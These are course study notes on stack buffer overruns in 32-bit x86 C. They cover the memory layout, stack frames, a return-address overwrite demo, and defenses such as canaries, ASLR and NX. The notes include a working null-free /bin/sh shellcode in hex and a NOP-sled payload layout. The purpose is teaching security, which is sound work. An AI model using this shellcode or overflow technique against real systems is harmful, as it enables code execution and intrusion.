# Module 03: Software Security — Buffer Overruns

> **Source materials:** [notes.txt](file:///c:/Users/hugoy/OneDrive/Desktop/CSC347%20Materials/Buffer%20Overruns/notes.txt), [memory.c](file:///c:/Users/hugoy/OneDrive/Desktop/CSC347%20Materials/Buffer%20Overruns/memory.c), [stack.c](file:///c:/Users/hugoy/OneDrive/Desktop/CSC347%20Materials/Buffer%20Overruns/stack.c), [stack.s.txt](file:///c:/Users/hugoy/OneDrive/Desktop/CSC347%20Materials/Buffer%20Overruns/stack.s.txt), [stateOfStack.txt](file:///c:/Users/hugoy/OneDrive/Desktop/CSC347%20Materials/Buffer%20Overruns/stateOfStack.txt), [internalHack.c](file:///c:/Users/hugoy/OneDrive/Desktop/CSC347%20Materials/Buffer%20Overruns/internalHack.c), [shellcode.txt](file:///c:/Users/hugoy/OneDrive/Desktop/CSC347%20Materials/Buffer%20Overruns/shellcode.txt), [preventing.txt](file:///c:/Users/hugoy/OneDrive/Desktop/CSC347%20Materials/Buffer%20Overruns/preventing.txt)

---

## 1. C Memory Model, Alignment & Endianness (32-bit x86)

### 1.1 Data Sizes & Pointer Arithmetic
On a 32-bit x86 system:
- `sizeof(char) = 1`, `sizeof(short) = 2`, `sizeof(int) = 4`, `sizeof(long) = 4`, `sizeof(float) = 4`, `sizeof(double) = 8`.
- **All pointers are 4 bytes (32 bits)** because they hold addresses from `0x00000000` to `0xffffffff`.
- **Pointer arithmetic scales by `sizeof(*ptr)`**:
  - For `char *c`: `c++` advances by **1 byte**.
  - For `int *p`: `p++` advances by **4 bytes**.

### 1.2 Alignment & Little-Endian Byte Order
- **Alignment**: The CPU fetches memory in 4-byte words on 4-byte boundaries (`k * 4`). Unaligned multi-byte reads can trigger a bus error on strict architectures.
- **Little-Endian (x86)**: Multi-byte integers and addresses are stored with the **least significant byte (LSB) first** (at the lowest address).

```c
// From memory.c
int i = 0x12345678;
char *c = (char *)&i;
printf("%x %x %x %x\n", c[0], c[1], c[2], c[3]);
// Output on x86: 78 56 34 12
```
Similarly, the stack address `0xbffffce4` appears in a 4-byte memory dump as `e4 fc ff bf`.

---

## 2. The Call Stack & x86 Assembly

### 2.1 Key Registers
- `esp`: **Stack Pointer** — points to the top of the stack (lowest address currently in use; the stack grows *upward* toward lower addresses).
- `ebp`: **Base / Frame Pointer** — fixed reference for the current function's stack frame (locals are at negative offsets `-k(%ebp)`; arguments are at positive offsets `+k(%ebp)`).
- `eip`: **Instruction Pointer** — address of the next machine instruction to execute.
- `eax, ebx, ecx, edx`: General-purpose registers (`eax` also holds return values).

### 2.2 Stack Frame Layout (`sumNums(3, 7)` in `stack.c`)

When `main` calls `sumNums(3, 7)`:
1. Caller pushes arguments right-to-left (`pushl $7`, `pushl $3`).
2. `call sumNums` pushes the **return address (`ret`)** onto the stack and jumps to `sumNums`.
3. Callee prologue runs:
   ```assembly
   pushl %ebp          # Save caller's frame pointer (sfp)
   movl  %esp, %ebp    # Set new frame pointer
   subl  $40, %esp     # Allocate space for local variables
   ```

```text
Low Addresses (Top of Stack)
  esp -> 0xbffffc30:  c[0..3]       (-40(%ebp))
         0xbffffc34:  c[4..7]
         0xbffffc38:  c[8..11]
         0xbffffc3c:  c[12..15]
         ...
         0xbffffc48:  sum           (-16(%ebp))
         0xbffffc4c:  i             (-12(%ebp))
         ...
  ebp -> 0xbffffc58:  sfp           (Saved Frame Pointer)
         0xbffffc5c:  ret           (Return Address -> 0x080484da in main)
         0xbffffc60:  n = 3         (+8(%ebp))
         0xbffffc64:  m = 7         (+12(%ebp))
High Addresses (Bottom of Stack)
```

### 2.3 Essential GDB Commands
```bash
gcc -g -o stack stack.c     # Compile with debug symbols
gdb stack
(gdb) break 88
(gdb) run
(gdb) info registers        # Inspect esp, ebp, eip, etc.
(gdb) disassemble main      # View assembly instructions
(gdb) x/24w $esp            # Examine 24 4-byte words starting at esp
(gdb) print &hacked         # Find address of a target function
(gdb) set {int}0xbffffa8c = &hacked   # Overwrite return address in memory
```

---

## 3. Stack-Based Buffer Overrun Exploitation

Because C does not perform bounds checking on arrays, writing past the end of a stack buffer `c` overwrites adjacent local variables, the saved frame pointer (`sfp`), and finally the **return address (`ret`)**. When the function executes `ret`, it pops the overwritten address into `eip`, hijacking control flow.

### 3.1 Redirecting Control Flow (`internalHack.c`)

```c
#include <stdio.h>

void hacked() {
    printf("Hacked\n");
}

void f() {
    char c[1];
    int *ref;
    int i;

    // Overwrite past c[0] to locate offset on stack (0x41 = 'A')
    // for(i = 0; i < 20; i++) c[i] = 'A';

    // Exact overwrite of the saved return address at c + 16:
    ref = (int *)(c + 16);
    *ref = (int)&hacked;
}

int main(int argc, char **argv) {
    f();   // Returns into hacked() instead of main()!
}
```

---

## 4. Writing Shellcode

When there is no convenient `hacked()` function in the binary, the attacker places machine code (**shellcode**) directly into the buffer and overwrites `ret` to jump into that buffer—typically to spawn `/bin/sh`.

### 4.1 The `execve("/bin/sh", name, NULL)` Syscall (32-bit Linux)
Via `int $0x80` (syscall `0xb` = `11` for `execve`, `0x1` for `exit`):
- `eax = 0xb` (syscall number)
- `ebx` = address of `"/bin/sh\0"` (`name[0]`)
- `ecx` = address of `name` array (`{ &"/bin/sh", NULL }`)
- `edx` = address of `NULL` (`&name[1]`)

### 4.2 Position-Independent Trick & Eliminating Null Bytes (`\x00`)
Shellcode injected via `strcpy()` or `gets()` **cannot contain `\x00`**, because `\x00` terminates C strings. Two techniques solve this:
1. **Finding the address of `"/bin/sh"` dynamically**: Use `jmp` to a `call` right before `"/bin/sh"`. `call` pushes the address of `"/bin/sh"` onto the stack, which `popl %esi` immediately pops into `esi`.
2. **Replacing `\x00` instructions**:
   - `movl $0x0, 0xc(%esi)` → `xorl %eax, %eax` followed by `movl %eax, 0xc(%esi)`
   - `movl $0xb, %eax` → `movb $0xb, %al`
   - `movl $0x1, %eax; movl $0x0, %ebx` → `xorl %ebx, %ebx; movl %ebx, %eax; inc %eax`

### 4.3 Final Null-Free Shellcode & NOP Sled Payload
```c
// 38-byte null-free /bin/sh shellcode (from shellcode.txt)
char shellcode[] =
    "\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b"
    "\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd"
    "\x80\xe8\xdc\xff\xff\xff/bin/sh";
```
To tolerate slight shifts in stack addresses, attackers prepend a **NOP sled** (`\x90` = no-operation) and repeat the guessed return address at the end:

```text
[ \x90\x90...\x90 (NOP sled) ] [ shellcode ] [ \x44\xb0\xff\xbf repeated (ret -> NOP sled) ]
```

---

## 5. Defenses & Mitigations

| Defense | Mechanism | Limitations / Bypass |
| :--- | :--- | :--- |
| **Stack Canaries (SSP)** | Places a random value before `ret` and verifies it hasn't changed before returning. | Requires recompilation; can be bypassed by overwriting function pointers or leaking the canary (e.g., via format string). |
| **ASLR** | Randomizes stack, heap, and library base addresses at process startup. | Can be defeated by info-leak bugs or brute-forcing on 32-bit systems. |
| **Non-Executable Stack (NX / DEP)** | Marks stack memory non-executable so injected shellcode cannot run. | Does not prevent **Return-Oriented Programming (ROP)** or overwriting function pointers. |
| **Safe C Functions** | Replace `gets`→`fgets`, `strcpy`/`sprintf`→`snprintf`, unbounded `scanf %s`→bounded `%Ns`, `strlen`/`strcmp`→`strnlen`/`strncmp`. | `strncpy`/`strncat` can still leave buffers unterminated or cause off-by-one bugs. |
| **`libsafe`** | Intercepts unsafe libc calls and checks against current stack frame bounds. | Fails on statically linked binaries or custom `while (*c != '\0') *p++ = *c++;` loops. |
| **Memory-Safe Languages** | Use Java, C#, ML, Rust, etc. | Legacy C libraries linked into the runtime may still be vulnerable. |
